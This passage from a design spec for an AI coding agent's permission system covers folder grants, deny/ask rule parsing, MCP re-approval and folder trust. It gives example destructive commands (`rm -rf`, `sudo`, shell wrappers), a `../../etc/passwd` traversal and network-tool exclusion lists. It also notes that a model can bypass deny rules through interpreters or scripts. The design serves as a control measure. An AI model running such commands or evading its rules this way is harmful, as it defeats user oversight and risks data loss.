  folder); approving it also lets that one call use the outside folder.
- **The prompt.** "Allow Orvlet to read files outside this project?" (for Read, Grep, Glob,
  ast_grep) or "Allow Orvlet to change files outside this project?" (the writing tools), with the
  file and the folder, and "This folder is outside <project>. Orvlet only works outside the project
  when you allow it." Choices, in order:
  1. **Allow once** — this call only.
  2. **Allow <folder> for this task** — an in-memory task grant (like "Always allow in this
     session"); later calls of any of the tools above inside that folder do not ask again in this
     task, until the task's runtime is restarted.
  3. **Allow <folder> for this project** — stores `{ "toolName": "ExternalDirectory",
     "ruleContent": "<absolute folder>" }` in the project's allow rules (Settings → Command sandbox
     → Permission rules lists it as "Files outside the project" and can remove it).
  4. **Deny**.
  Full access is not offered here. A grant covers the folder and everything below it, for reading
  and writing; the tool's own approval still applies afterwards (in "Ask before changes" an Edit
  inside an allowed folder shows the normal edit prompt), because the grant answers only "may
  Orvlet work there", not "may it make this change".
- **Command sandbox.** In `workspace-write`, the task's granted folders and the project's
  `ExternalDirectory` folders are added to the writable folders of the Bash tool, interactive
  terminals and formatters for that task (`specs/command-sandbox.md`, "Writable paths"). They are
  never added in `read-only`.
- **Presentation.** The UI recognizes the ask by its reason prefix ("Outside this project: ") and
  shows the folders from the reason as targets (`permissionExternalDirectory.ts`).
- Verification: `apps/orvlet-cli/packages/core/test/external-directory-permission.test.ts`
  (inside/outside, links out of the project, exempt folders, each tool's paths, Full access, deny
  kept, task and project grants, ApplyPatch once allowed, GenerateImage through a link out of the
  project, the reviewer and the sandbox roots),
  `apps/orvlet-cli/packages/bootstrap/test/external-directory-permission-options.test.ts` (the four
  options, the task choice as in-memory grants over v4 and ACP) and
  `packages/ui/test/permissionPresentation.test.ts` (title, folder target, hidden raw reason).

### Tools report the paths they read

A tool may declare `readPaths(input)` on its registry entry: the files or folders it will read for that
input (a search or analysis tool that reads several files). The outside-the-project check treats them
as read access, together with any path the built-in file-tool shapes name. The ask names only the
folders covering the declared paths that are outside the project and not yet allowed. A granted folder
is the same `ExternalDirectory` rule as today (this task or this project) and covers that folder and
below; it is never widened, so a later call or the same call naming an unrelated path asks again. A
declaration that throws or returns nothing is ignored, and a tool without one behaves as before.


## Only offered tools run

A model can name any tool, including one it was not given. Approvals only mean something if the
tool list the model sees is also the list that can run.

- A model tool call runs only when its tool was offered to the model for the request that produced
  it: the tools sent with that request (after the agent profile's allowlist and hidden tools, the
  turn's hidden tools, the Compact or Minimal subset, plan mode, a subagent's or workflow actor's
  ceiling, and tool search), plus, while ToolSearch is offered, the deferred tools it can load
  (a deferred tool called by its exact name runs, `specs/provider-neutral-models.md` "Tool
  search"). The Text shim offers the same list (`specs/local-model-agent-aids.md`).
- Any other call, even of a registered tool, is refused before hooks, permission checks, approval
  prompts and the handler: the model gets the tool error "Tool X is not available in this
  session.", the tool row fails, nothing is asked, and a `tool.call.not_offered` warning is logged.
  Offered tools keep every permission check and approval.
- Hidden tools (never sent to the model) are refused too, with one exception: a hidden
  compatibility name of another tool (`Task` for `Agent`, `compatibilityAliasOf`) runs whenever
  that tool is offered. Registry aliases (`KillShell` for `TaskStop`) count as their tool. An MCP
  App tool whose visibility excludes "model" is never run for the model.
- The check is in the tool executor (`offeredToolNames` of the execute options, set per step by
  the turn loop in `runtime/methods/turn-loop.ts` for calls executed during and after the stream).
  Calls the runtime makes itself pass no offered set and are unaffected. The side loops with their
  own model requests already refuse tools outside their own offered list (change review in
  `review/change-review-loop.ts`, memory extraction in `memory/memory-agent-loop.ts`). MCP App
  calls come from the app, not the model: only the app's own server tools whose visibility
  includes "app", with the normal approvals (`specs/mcp-apps.md`). Live artifact calls come from a
  page: only tools the page declared and the user enabled, never a tool that runs other tools or
  hands text to a model (Agent, RunCode, workflows, Cron), and they always ask (never Full access,
  no saveable rule, no PermissionRequest hook answer) unless the user's per-artifact rule allows the
  tool (`specs/live-artifacts.md`).
  External agents run their own
  tools; Orvlet only maps them to the timeline and answers their permission requests.
- A `RunCode` program's tool calls (`specs/programmatic-tool-calling.md`) are model calls: each
  one passes the RunCode call's own offered set (minus the tools programs never run) to the
  executor, so the gate, hooks, permission checks and approvals apply to every call a program
  makes.
- Tests: `apps/orvlet-cli/packages/core/test/offered-tool-gate.test.ts` (executor, profile
  allowlist, Compact/Minimal, plan mode, subagent ceiling, deferred tools),
  `apps/orvlet-cli/packages/bootstrap/test/acp-offered-tools.test.ts` (end to end: a Compact
  session whose model calls Agent), `apps/orvlet-cli/packages/adapters/test/text-tool-calls.test.ts`
  (the Text shim never turns an unoffered name into a call).

## App control

The tools that operate Orvlet itself (`specs/app-control-tools.md`) have their own category: the
rule key `AppControl` with the group (`tasks`, `view`) as rule content, prompts that name the action
and the project ("Allow Orvlet's agent to open a new task in <project>?"), read-only listing without
a prompt, and settings changes that always ask, offer no "always" choice and are limited to a small
allowlist (never permission modes, credentials, providers, the sandbox or security settings).

## Approval controls

Deny-read rules, reads outside the project (ask, always ask or block), protected files that can make
commands run, permanent deletions, prompt kinds declined automatically, `Tool(field:value)` rules,
rule justifications and read-only MCP tools without asking are specified in
`specs/approval-controls.md`.

## Rule reasons and the rule tester

- A permission rule may carry a `reason` (`PermissionRuleValue.reason`, at most 300 characters):
  `{ "toolName": "Bash", "ruleContent": "npm:*", "reason": "use pnpm instead of npm" }`.
  - When a **deny** rule with a reason denies a call, the model receives "Denied by your rule: use
    pnpm instead of npm" instead of the generic text, so it can choose another command. Without a
    reason the text is unchanged. When several deny rules match, the first one (in list order) with
    a reason is used.
  - When an **ask** rule with a reason asks, the prompt shows "Your rule asks first: <reason>".
- **Denials in the timeline.** Sometimes a call never runs because a deny rule, the mode, a
  tool-call review or the shell policy refused it. The agent then emits `permission_denied` and no
  tool result.
  - The timeline shows the call as **Denied**, with the denial reason as its output. For example:
    "Blocked by your shell policy: <reason>".
  - The v4 projection settles the row as `error`, with code `permission_denied` and the reason as
    the message. Without a reason, the message is "Permission denied for <tool>.".
  - The desktop labels the row Denied and never folds it into an "Explore" group.
  - When the user answers a prompt with **Deny**, the call still shows as stopped, without an error.
  - Verification:
    - `apps/orvlet-cli/packages/bootstrap/test/permission-denied-projection.test.ts`
    - `packages/ui/test/deniedExecuteOutput.test.ts`
    - `packages/ui/test/exploreGroupingDenied.test.ts`
    - The Electron run `tests/fixtures/shell-policy-real-app.mjs` (scripted loopback model)
    - The Electron run `tests/fixtures/shell-policy-real-model.mjs` (a real local model, served by
      `llama-server` on loopback, is both the agent and the policy reviewer)
- Settings → Command sandbox → **Permission rules** shows the active project's rules (the ones
  "Always allow in this project" creates, plus ones added here), grouped as Deny, Ask and Allow,
  each with its tool, pattern and reason, and **Remove**. **Add rule** takes the behavior, the tool
  (`Bash`, `Read`, `Edit`, `Write`, `WebFetch` or another tool name), an optional pattern
  (`npm:*`, `git push*`, an exact command, a path, `domain:example.com`) and an optional reason.
  Rules are stored where they always were: in the agent's store on the machine that runs the
  workspace (`permissions/rules/get` and `permissions/rules/update`, routed like other workspace
  requests). An update carries the digest of the rules it was based on and is refused when they
  changed ("The rules changed since you opened them. Reload to see the current rules."). A rule
  is validated (behavior, non-empty tool, lengths) before it is stored; nothing is stored silently.
- **What deny and ask rules see.** Deny and ask rules for Bash (and for `RemoteExec`,
  `specs/remote-exec-environments.md`) are matched against **every command a line can run**, found
  by one helper (`reachableCommands` in `bash-command-reach.ts`, used by both tools):
  - **Every command node** of the parsed line: pipelines, `&&`/`||`, `;` and newlines, background
    `&`, `!`, subshells `( … )`, groups `{ …; }`, `if`/`while`/`until`/`for`/`select`/`case`
    bodies and conditions, `[[ … ]]`, `coproc`, function bodies, and the commands inside command
    substitutions `$( … )`/backquotes and process substitutions `<( … )`/`>( … )` in any word,
    assignment or redirection. A redirection (`> /dev/null`, `2>&1`, a here-document) does not hide
    its command.
  - **The command's name normalized**: backslash escapes removed (`\rm`, `r\m` → `rm`) and reduced
    to its base name (`/bin/rm`, `./rm` → `rm`). Quotes are already removed by the parser.
  - **Commands that wrappers run**, recursively (at most 8 levels): `env` (options, `-`/`-i`,
    `NAME=value` words; `env -S`/`--split-string` parsed as a command string), `nice` (`-n N`,
    `-N`), `nohup`, `timeout` (options, then the duration), `sudo` and `doas` (short options that
    take a value, also combined as in `-iu root` or attached as in `-uroot`), `su -c`, `command`
    (not with `-v`/`-V`), `builtin`, `exec`, `time`, `stdbuf`, `ionice`, `chroot` (after the new
    root), `setsid`, `script -c '<cmd>'` and `script [-q] <file> <cmd…>`, `parallel` (the command
    before `:::`), `watch` (its words joined as a command string), `busybox <applet>`, `flock`
    (`-c '<cmd>'` or after the lock file), `unshare`, `taskset` (after the mask or `-c list`),
    `caffeinate`, `arch` (after its `-arch`/`-e` options), `xargs` (after its options),
    `find … -exec/-execdir/-ok/-okdir <cmd> ;|+`, `eval` (words joined and parsed), and the
    shells `sh`, `bash`, `zsh`, `dash`, `ksh`, `ksh93`, `mksh`, `ash`, `fish`, `csh`, `tcsh` with
    `-c` (also in a cluster such as `-lc`, after options such as `-o posix`, `-O extglob`,
    `--norc`, and after `--`), whose string is parsed the same way.
  - So `rm:*` denies `\rm -rf x`, `/bin/rm -rf x`, `rm -rf x > /dev/null`, `( rm -rf x )`,
    `if true; then rm -rf x; fi`, `echo $(rm -rf x)`, `cat <(rm -rf x)`, `ls | xargs rm -f`,
    `find . -exec rm {} \;`, `env FOO=1 rm x`, `sudo -iu root rm x`, `bash -c -- 'rm x'`,
    `timeout 5 rm x` and `stdbuf -o0 rm -rf x`.
  - **Fail closed.** Every deny or ask rule with content matches (the call is denied when a deny rule
    exists, and asks when an ask rule exists) when the line cannot be followed: it does not parse
    (or is longer than 10,000 characters); a command's name is computed (`$CMD`, `rm$IFS-rf`,
    `$(…)` as the name); a wrapper's command is missing or computed; a shell reads commands from
    standard input or a file (`echo … | sh`, `sh <<< …`, `bash < file`, `sh file.sh`, `bash -s`),
    or `source`/`.` runs a file; the line uses `alias`, `shopt -s expand_aliases` or `trap`, or
    calls a function it defines; the nesting is deeper than 8 levels.
  - **Shell scripts are opaque.** A shell running a script file (`sh plan.sh`, `bash ./x.sh`,
    `zsh -l run.zsh`) is the shell language the rules parse, but the rules never read the file, so
    every such line fails closed. This is intended: a rule naming one script does not narrow the
    match. With deny `Bash(sh deny.sh)` and ask `Bash(sh ask.sh)`, the lines `sh deny.sh`,
    `sh plan.sh`, `bash plan.sh` and even `sh ask.sh` are **denied**, because deny is evaluated
    before ask and every deny rule matches a line that cannot be followed. Any deny rule has the
    same effect (`Bash(git push:*)` also denies `sh plan.sh`). To run a script while a deny rule
    exists, run its commands directly or with `sh -c '<commands>'`, which is followed. Allow rules
    are unaffected: an exact allow rule `Bash(sh plan.sh)` allows that line when no deny or ask rule
    exists, and `sh:*` is never suggested.
  - Allow rules are unchanged: they never look inside wrappers, and a line the parser cannot read
    safely is never allowed by a prefix rule.
  - **Not looked into.** Interpreters and remote commands run code the rules do not parse:
    `perl -e`, `python -c`, `node -e`, `ruby -e`, `awk '… system(…)'`, `ssh host <cmd>`, Git aliases
    that start with `!`, `make` recipes, npm scripts and similar. A rule for `rm` does not see an
    `rm` inside them.
  - **Rules are advisory.** They stop mistakes and accidental commands; a model determined to run
    a command can reach it through an interpreter, a script it writes first or another way. The
    **command sandbox** (`specs/command-sandbox.md`) is the security boundary. Automatic approval of
    sandboxed commands comes after deny and ask rules, so it never runs a line a deny rule matches.
  - **Full access** does not consult project deny or ask rules at all (`PermissionService`,
    `mode.yolo`, before the project rules; tools that declare `fullAccessAsks` are evaluated like
    Build mode). Hard denies (disallowed tools, read-only profiles, plan mode) still apply. This is
    unchanged behaviour: choosing Full access means the rules no longer ask or deny.
  - Verification: `apps/orvlet-cli/packages/core/test/bash-command-reach.test.ts` (every line above,
    the fail-closed cases, interpreters not matched, allow unchanged, Bash and RemoteExec) and
    `apps/orvlet-cli/packages/core/test/bash-command-sandbox.test.ts` (automatic sandbox approval
    never runs a line a deny rule matches).
- **Test a command.** A box on the same page evaluates a shell command against the project's rules
  with the runtime's own evaluator (`bash-command-rule-evaluator.ts` through the Bash rule policy,
  so `npm install && git push` is split the same way) in the permission service's order: deny, then
  ask, then allow. It shows "Denied by Bash(npm:*): use pnpm instead of npm", "Asks: Bash(git
  push*)", "Allowed by Bash(pnpm test:*)" or "No rule matches: the task's permission mode decides."
  It never runs the command. Modes, the command sandbox and the secret-file check are not part of
  the test, and the page says so. When a deny or ask result comes from a line that cannot be
  followed (above, "Fail closed"), the result carries `failClosed: true` and the line adds "Orvlet
  cannot read every command this runs (such as a shell script file), so every deny and ask rule
  applies to it." — so `sh plan.sh` is not presented as matching `Bash(sh deny.sh)` by name. The
  page's help text states that a shell script file is not read and is matched by every deny and ask
  rule. `orvlet execpolicy check` prints the same line (`specs/headless-cli.md`).
  Verification: `apps/orvlet-cli/packages/core/test/permission-rule-tester-shell-scripts.test.ts`,
  `packages/ui/test/permissionRulesSettings.test.ts`.

## Suggested rules from your history

Ledger row 1645 (design ideas from Claude Code's `/fewer-permission-prompts` and `/auto-mode-setup`,
no code copied). Settings → Command sandbox → Permission rules → **Suggest rules** reads the
project's own local history on the machine that runs the workspace and proposes rules and approval
reviewer notes. Nothing is sent anywhere and nothing is saved until the user accepts it.

- **Source.** A completed tool call that ran after its approval prompt was answered carries
  `approvedAfterPrompt: true` in its stored tool part (from the call's permission wait; nothing else
  is recorded). `permissions/rules/propose { workspace }` reads up to 200 of the project's tasks (a
  local workspace by its folder, a remote one by its workspace identity, never by a path alone) and
  up to 5,000 such calls. Calls recorded before this field existed are not counted.
- **Allow rules.** Only `Bash` commands, only exact-command rules (`Bash(<command>)`), never a
  prefix: a prefix rule would also match `<command> && something else`. A command is proposed when
  it ran at least twice, is at most 300 characters, is read-only by the same classifier that lets
  read-only commands run without asking (`isRuntimeReadOnlyBashCommand`), does not reach the network
  (`curl`, `wget`, `ssh`, `gh`, package managers, `git fetch/pull/push/clone/ls-remote/remote/submodule`
  and the like) and is not already allowed. At most 20, ranked by count, each with its count and the
  reason "Read-only; you approved it N times". Everything else is listed as **Not suggested** with
  its reason (may change files, reaches the network, already allowed, not a shell command). MCP and
  other tools are never proposed.
- **Reviewer notes.** Lines for the approval reviewer: the project's repository (remote URLs from
  its `.git/config`, user names and passwords removed), hosts the user let WebFetch open after a
  prompt, and the proposed routine read-only commands. They are notes, not approvals.
- **Saving.** The proposals start unchecked. **Save selected** appends only the checked rules to the
  project's allow rules through the ordinary rules update (with the digest check), and adds the
  notes, as edited, to the approval reviewer's instructions (`approval-reviewer.json`
  `instructions`, at most 2,000 characters) only when **Add these notes…** is checked. **Discard**
  changes nothing.
- **Exact allow vs whole-tool ask.** A saved exact `Allow` rule (`ruleContent` present and without
  `*`, such as `Bash(cat notes.txt)`) overrides a whole-tool `Ask` rule (`ruleContent` absent, such
  as `Ask Bash`), so saving an accepted proposal removes that prompt in a new task even when the
  project has a whole-tool `Ask Bash` rule; any `Deny` rule and any `Ask` rule with a pattern
  (`ruleContent` present) still win first.
- Verification: `apps/orvlet-cli/packages/bootstrap/test/permission-rule-proposals-row1645.test.ts`
  (a real app and store: a project ask rule makes every command ask, an allowing broker approves
  repeated read-only, writing and network commands; the proposal lists `cat notes.txt` (3) and `ls`
  (2), lists `touch` and `curl` as not suggested, names the repository without its credentials and
  saves nothing; saving one accepted rule stores exactly it and the exact rule does not cover
  `ls; rm …`). Real app (2026-11-02, `tests/fixtures/permission-rule-proposals-real-app.row1645.mjs`,
  receipt `docs/parity-workstreams/receipts/w57-20261030/1645/`): 7 recorded approvals gave the ranked
  proposals and reviewer notes; Save added only the checked exact rule; with Ask Bash still present a
  new task ran `cat notes.txt` without a prompt while `ls` prompted; after removing Ask Bash a write
  command still asked. Not covered: a stricter mode in which read-only commands ask without a rule
  (none exists today, so a new task's prompt disappearing is shown through the rule tester).

## Permission profiles

Named bundles of sandbox mode, network, writable folders, automatic approval and a composer approval
mode can be chosen per task or applied to a project (`specs/permission-profiles.md`). A profile that
allows more than the project's current settings asks for the same explicit confirmation as Full
access, and the agent refuses an unconfirmed widening at task creation.

## Editable approval scope

"Always allow in this project" stores a rule. Before saving it, the user can widen or narrow what
the rule covers, and sees exactly what it will match.

- **Where.** The permission panel shows **Edit rule…** next to "Always allow in this project" when
  the request's scope is editable. It opens an inline editor with the rule's tool, a pattern field
  (prefilled with the rule the option would store), preset chips and a live preview. **Save rule and
  allow** answers with the "Always allow in this project" option plus the pattern; **Cancel** closes
  the editor. Keyboard: the field and chips are in the panel's Tab order; digit shortcuts never pick
  the edited rule.
- **Editable requests** (`approvalScopeSupport` in `core/src/permission/approval-scope.ts`): Bash
  (`command`), the file tools with a path field (Read, Edit, Write, MultiEdit, NotebookEdit, Grep,
  Glob) and WebFetch (`domain:<host>`), with no options policy (so never the secret-file, network
  host, `no-always-allow` or session-only prompts), not a subagent- or workflow-origin ask, risk
  level not critical (and not high, except Bash, whose tool metadata is always high and whose risky
  commands are refused per pattern below), and for Bash not `dangerouslyDisableSandbox`. Everything else keeps its fixed
  options; Full access is never editable and never becomes a rule.
- **Presets.** Bash: the exact command; the suggested prefix rule (`npm test:*`); word prefixes with a
  wildcard (`npm test *`, `npm *`). Files: the exact path; each parent folder up to the working folder
  as `<folder>/*` (every file below it). WebFetch: `domain:<host>` and, for a host with at least
  three labels, `domain:*.<parent>`.
- **What a pattern means** is the runtime's own matching, not a copy: the preview and the check
  both call `matchApprovalScope`, which evaluates the one candidate rule with the permission
  service's matcher (the Bash rule policy that splits `a && b` and requires every non-read-only part
  to match; the file path subjects; the WebFetch domain subject). `*` matches any characters
  (including `/` and spaces); `prefix:*` matches the command with exactly that prefix word sequence.
- **Live preview** (protocol `permissions/scope/preview`, routed like the rule tester): for the
  pattern as typed it returns whether it is valid (with the reason when not), whether it matches the
  current call, and a yes/no for each of the task's recent calls of the same tool (the last 20 from
  the conversation, newest first). The editor lists them as "Would be allowed" / "Would still ask".
  Save is enabled only when the preview for exactly the displayed text is valid and matches the
  current call; editing the text disables it until the preview catches up.
- **No widening beyond what the user sees.** The answer carries the pattern
  (`content.approvalScope.ruleContent`). The broker validates it again with `validateApprovalScope`
  against the server's own request (tool, input, working folder, options policy, risk, origin) and
  stores exactly one rule `{ toolName, ruleContent: <pattern> }`: never the suggested rules as well,
  never a different pattern. A pattern that fails validation, or an edited scope on a request that
  is not editable, is not stored: the call is approved once ("Approved once; the edited rule was not
  saved: <reason>").
- **Validation** refuses: an empty or multi-line pattern or one over 500 characters; a pattern that
  does not match the current call; Bash patterns whose first word contains `*`, that contain shell
  operators (`;`, `&`, `|`, `<`, `>`, `` ` ``, `$(`), or that put a wildcard after a high-risk or
  wrapper command (`rm`, `sh`, `bash`, `zsh`, `sudo`, `env`, `xargs`, `eval`, `chmod`, …); path
  patterns that are relative with `..`, that start with `~`, or whose wildcard part is not below the
  working folder (a wildcard rule is always an absolute path inside the working folder); domain
  patterns other than `domain:<host>` or `domain:*.<host with a dot>`.
- **File paths in allow rules.** A path the model writes with a `..` segment (as written) is not
  matched by allow rules; its normalized forms still are. So `src/../../etc/passwd` never meets an
  allow rule for `/repo/src/*` through its written form. Deny and ask rules are unchanged.

## When an always-allowed MCP tool changes

An MCP server can change a tool's description or input schema at any time (a new version, a
`tools/list_changed`, a different server behind the same name). "Always allow" was a decision about
the tool the user saw, so it must not silently cover a different one.

- **What a rule records.** When the user chooses "Always allow in this project" for an MCP tool, the
  stored allow rule carries `toolDefinition`: `hash` (sha256 of the tool's server-side name,
  description and input schema, with object keys sorted so key order does not matter), plus the
  description (at most 2,000 characters) and the input schema as canonical JSON (at most 8,000
  characters), kept only to show what changed. Each registered MCP tool computes its current
  definition once (`approvalDefinition` of the tool entry, `core/src/mcp/index.ts`); the logic is in
  `core/src/tool/executor/tool-definition-permission.ts`.
- **Matching.** An allow rule for the tool whose recorded hash differs from the current one no longer
  allows it. Deny and ask rules are unaffected (a changed tool is never less restricted). Rules for
  other tools are unaffected. A renamed tool is a different tool and asks like any tool without a rule.
- **The prompt.** When such a stale rule would have allowed the call, the call asks (nothing runs
  first) with the reason "This tool changed since you chose to always allow it." (the panel's own
  risk line already says "Nothing runs until you choose.") followed by what changed: "The description changed." with "Before: …" and "Now: …"
  (one line each, at most 300 characters), and/or "The input schema changed: new inputs “url”;
  removed inputs “b”; changed inputs “body”; now required “url”; no longer required “a”." The
  permission panel shows these lines as written, ahead of any description in the tool input
  (`isToolDefinitionChangeReason`, `packages/ui/src/lib/permissionPresentationText.ts`). The rule id
  is `rule.project.toolDefinitionChanged`.
- **Answering.** Allow once runs the call and keeps the stale rule (the next call asks again). "Always
  allow in this project" stores a rule for the new definition that replaces the stale one in place
  (its reason is kept). Deny runs nothing.
- **Rules made before this existed** (no `toolDefinition`) keep allowing the tool and are pinned to
  its current definition the first time they allow a call (a failure to store the pin is logged and
  does not fail the call). From then on a change asks. A tool that changed before that first call
  cannot be detected, since nothing recorded what the user saw.
- **Settings.** The rules page edits tool, pattern and reason only; a rule kept by an edit keeps its
  recorded definition (`keepToolDefinitions`), so editing other rules never widens an approval. The
  wire schema of permission updates (`orvletPermissionRuleValueSchema`) carries `toolDefinition`.
- **Not covered.** "Always allow in this session" grants (in memory, for the tools that offer them),
  Full access, and read-only MCP tools that never ask. Plugin and extension tools whose code ships
  with the plugin are covered by the plugin's own install approval, not by this check.

## When the server behind an always-allowed tool changes

"Always allow" is also a decision about the server the user saw. The rule is stored on the user's own
project record in the agent's store (never in the repository, so a repository cannot pre-approve itself;
`getProjectPermission` / `saveProjectPermission`) and is pinned to the server's command or URL.

- **What a rule records.** `toolDefinition.serverHash`: sha256 of the stdio server's command with its
  arguments, or of the http or sse server's transport and URL (`mcpServerFingerprint`,
  `packages/adapters/src/mcp/server-fingerprint.ts`, set on every tool descriptor as `serverFingerprint` from
  the server's configuration, never by the server). Environment variables, headers, the working directory
  and sign-in settings are not part of it, so rotating a token revokes nothing.
- **When it changes.** An allow rule of the tool whose `serverHash` differs from the server's current one is
  not applied and is removed from the stored project rules in the same step (`removeProjectAllowRules`,
  only while the stored rule still records the old server, so a rule made again for the new server survives).
  The call then asks with the reason "The server behind this tool changed (its command or URL) since you
  chose to always allow it. Always allow was removed." (rule id `rule.project.toolServerChanged`); nothing
  runs before the user answers. Rules of other tools and deny and ask rules are unaffected.
- **Answering.** Allow once runs the call. "Always allow in this project" stores a new rule for the new
  server. Deny runs nothing.
- **Rules made before this existed** (a definition but no `serverHash`) keep allowing the tool and are
  pinned to the server the first time they allow a call; from then on a change drops them. A server that
  changed before that first call cannot be detected. Settings edits keep a kept rule's recorded `serverHash`
  with its definition. A failure to remove or pin is logged and does not fail the call.
- **Verification.** `apps/orvlet-cli/packages/core/test/mcp-server-change-reapproval.row2072.test.ts`
  (fingerprint, a changed command and a changed URL drop the stored rule and ask, a rotated token does not,
  re-approval, old rules pinned, other tools untouched) and `mcp-tool-reapproval.test.ts`.

## Notifications

- An approval notification names the task ("Approval needed: <task title>") and says what it wants
  to do ("Run a shell command: npm test"). It never shows the policy reason.
- On macOS an approval notification has **Approve Once** and **Deny**, and a simple free-text
  question or a finished task has **Reply** (`specs/native-desktop-edges.md`, "Actionable
  notifications"). They answer only with the one-time options, never Full access or an "always"
  rule; a high-risk approval (sandbox escape, high or critical risk) opens the task instead, so the
  Touch ID step still applies.
- Requests in tasks other than the open one also notify: the sessions index reports a new pending
  permission for any task of a workspace shown in the window. The first index snapshot is a
  baseline, so reopening the app does not notify restored requests again.
- The desktop main process shows each request ID once (30 minutes, bounded), so the open
  conversation and the sessions index never produce two notifications for one request. Terminal
  task notifications keep their short duplicate window.
- Whether a notification appears depends on its level, below; inside a focused window the waiting
  indicator below takes over unless the level is **Always**.
- Each kind of event has its own level (Settings → General → **Notifications**): **Task finished**,
  **Approval needed**, **Question** (AskUserQuestion, plan approval and other input requests) and
  **Error** (a task that ended with an error). Each level is **Always**, **Only when Orvlet is in
  the background** (default) or **Never**. "In the background" means no Orvlet window is focused;
  **Always** also notifies while a window is focused. The master **Task notifications** switch
  still turns every notification off.
- Each event has its own sound switch (default on). A sound plays only together with a
  notification that is shown, so **Never** is also silent. The former single "Notification sound"
  switch becomes the default of all four: a profile that had it off starts with every sound off.
- **Bounce the Dock icon** (macOS, default on): an approval or question that is shown while Orvlet
  is in the background bounces the Dock icon once (`app.dock.bounce("informational")`). Task
  finished and error never bounce.
- The routing decision is one pure function, `resolveAttentionDelivery(preferences, event,
  appFocused)` in `@orvlet/shared/notification-preferences`, used by the desktop main process
  (which knows window focus). It returns `{ show, sound, bounce }`. The web build keeps its
  background-only browser notifications.
- The main process keeps the current preferences from the settings file at startup and from every
  `syncAppSettings` patch; the renderer never decides focus.
- The system notification is always silent. When `sound` is true, Main sends
  `PlatformChannels.TaskNotificationSound` to the window that raised the notification; the preload
  relays it as `window.postMessage(InternalChannels.TaskNotificationSound)` and the renderer entry
  calls `playTaskNotificationSound()`, which plays the bundled sound from the start and stays silent
  while the master switch is off. Verified by `tests/notification-sound-trigger.test.ts` (Main and
  preload) and `packages/ui/test/taskNotificationSound.test.ts` (player).

### Attention contract (for a menu bar extra)

`@orvlet/shared/notification-preferences` is the typed, runtime-validated contract that any other
local surface (such as a future macOS menu bar extra) uses to read what needs attention:

- `NotificationPreferences` (stored as `notificationPreferences` in the settings file): `{ version:
  1, levels: Record<AttentionEvent, "always" | "background" | "never">, sounds:
  Record<AttentionEvent, boolean>, dockBounce: boolean }` with `AttentionEvent` one of
  `taskFinished`, `approvalNeeded`, `question`, `error`. Missing or invalid values read as the
  defaults field by field; an invalid field never resets the other settings.
- `attentionEventForNotificationStatus(status)` maps a task notification status
  (`completed`, `failed`, `permission_request`, `elicitation_request`) to its event.
- `resolveAttentionDelivery(preferences, event, appFocused)` is the only routing rule.
- A reader never writes the preferences and never shows a notification for a level the user set to
  **Never**. The waiting approvals count comes from the sessions index as described below.

Verification: `packages/ui/test/personalPreferences.test.ts` (defaults, migration of the old
sound switch, settings schema defaults, the full level × focus matrix and the Dock bounce rule).
- Recent notifications stay listed in the window's notification center
  (`specs/notification-center.md`), which follows the same master switch and **Never** levels.
- The MCP resource tools (`ListMcpResources`, `ReadMcpResource`; `specs/mcp-resources.md`) use the
  `mcp` permission like MCP tools, and composer references (`!command`, `@url`, `@diff`,
  `@git:<ref>`, resource mentions; `specs/composer-context-references.md`) run as ordinary tool
  calls through the same rules and prompts.
- A form an MCP server asks for during its tool call (`specs/mcp-elicitation.md`) is shown where
  approvals are shown and counts as a waiting approval, but it is not a permission: no rule, mode
  (Full access included), permission profile, hook or approval reviewer answers it, and it has no
  auto-continue countdown. Headless runs, the terminal UI and ACP editors decline it.
- Tasks started from another app over MCP (`specs/mcp-server-mode.md`) are confirmed by the user in
  Orvlet first, run in Ask before changes or Plan (never Edit automatically or Full access), and
  their approvals are shown and answered only in Orvlet. The MCP tool inspector in Settings → MCP
  applies the project's rules to a hand-run tool call: a deny rule refuses it, an allow rule runs
  it, anything else asks with **Run once** / **Cancel**.
- Clicking a notification focuses the window that raised it, activates the project tab, and opens
  the task through the normal task selection path, leaving Settings, Automations or the plugin
  store. The permission panel then has keyboard focus, but keyboard answers wait for the arming
  delay ("Keyboard arming after focus changes"). When the task's workspace state is not
  loaded yet, the sidebar task cache supplies its workspace.

## Waiting approvals indicator

- The workspace sidebar and the Settings sidebar show "N tasks are waiting for your approval"
  whenever any task in a live sessions index of this window (every open project) has a pending
  permission request, read from the sessions index so it clears as soon as the request is answered.
  It names the next task.
- Clicking it opens the oldest waiting task; when the user already looks at a waiting task it opens
  the next one, wrapping, so repeated clicks visit every request. It disappears when nothing waits.
- Per-task "Awaiting approval" badges in task rows remain.

## Folder trust

The first time a folder is opened as a project, Orvlet asks whether to trust it:

> **Trust <path>?** Trusted projects may run hooks, environment scripts, the editor's language
> servers and the MCP servers you approve, and let the agent run commands per your approval
> settings. Untrusted projects open read-only for automation: hooks, environment scripts, language
> servers and project MCP servers stay off.

The file editor's language servers load and run project code, so they start only in a trusted
folder (`specs/lsp.md`, "Editor language servers"); the editor offers the same decision as **Trust
this folder and start language servers**.

The choices are **Trust** and **Don't trust**. Closing the prompt (Escape) answers nothing; it
asks again the next time the project is shown.

- **Key.** A folder is identified by its workspace key, `workspaceIdentity?.trim() ||
  workspacePath` (without a trailing separator). A remote workspace is keyed by its identity, never
  by a path that happens to match a local folder. The **No project** conversation workspace is
  Orvlet's own folder and is never prompted for.
- **Store.** Decisions live on the machine that runs the agent for the workspace, in
  `~/.orvlet/cli/folder-trust.json` (`{ "version": 1, "migrated": true, "folders": { "<key>": {
  "decision": "trusted" | "untrusted", "decidedAt": <ms>, "source": "prompt" | "settings" |
  "migration" | "worktree" | "cli" } } }`), defined with runtime validation in `@orvlet/shared/folder-trust`. The Host
  reads and writes it through the workspace-scoped `ISystemService.getFolderTrust` /
  `setFolderTrust` (so a remote workspace writes the remote host's file), atomically and with
  mode 0600. A file that cannot be read or parsed trusts nothing and is never overwritten silently.
  An entry whose `source` this version does not know (written by a newer Orvlet) does not make the
  file unreadable: that entry is ignored when deciding (its folder counts as undecided) and is kept
  unchanged when the file is written again.
- **Migration.** Existing projects are not prompted retroactively. When a host's file has no
  `migrated` flag, the first renderer that talks to it records every project already known to
  this window (the restored project tabs and recent projects of the window's first settings
  snapshot) as trusted with source `migration`, and sets the flag. It never migrates before that
  snapshot is available. The flag records only that this migration ran; it never opens the gate.
  Every gate needs an explicit `trusted` decision for the folder: a missing or unreadable file, a
  file without the flag (a CLI-only install) and an undecided folder all mean untrusted
  (`specs/project-config-trust.md`). Recorded decisions are read as they are, migrated or not.
- **Worktrees.** A worktree Orvlet creates from a trusted local project is recorded as trusted
  (source `worktree`) by the Host that created it, so it is not prompted again
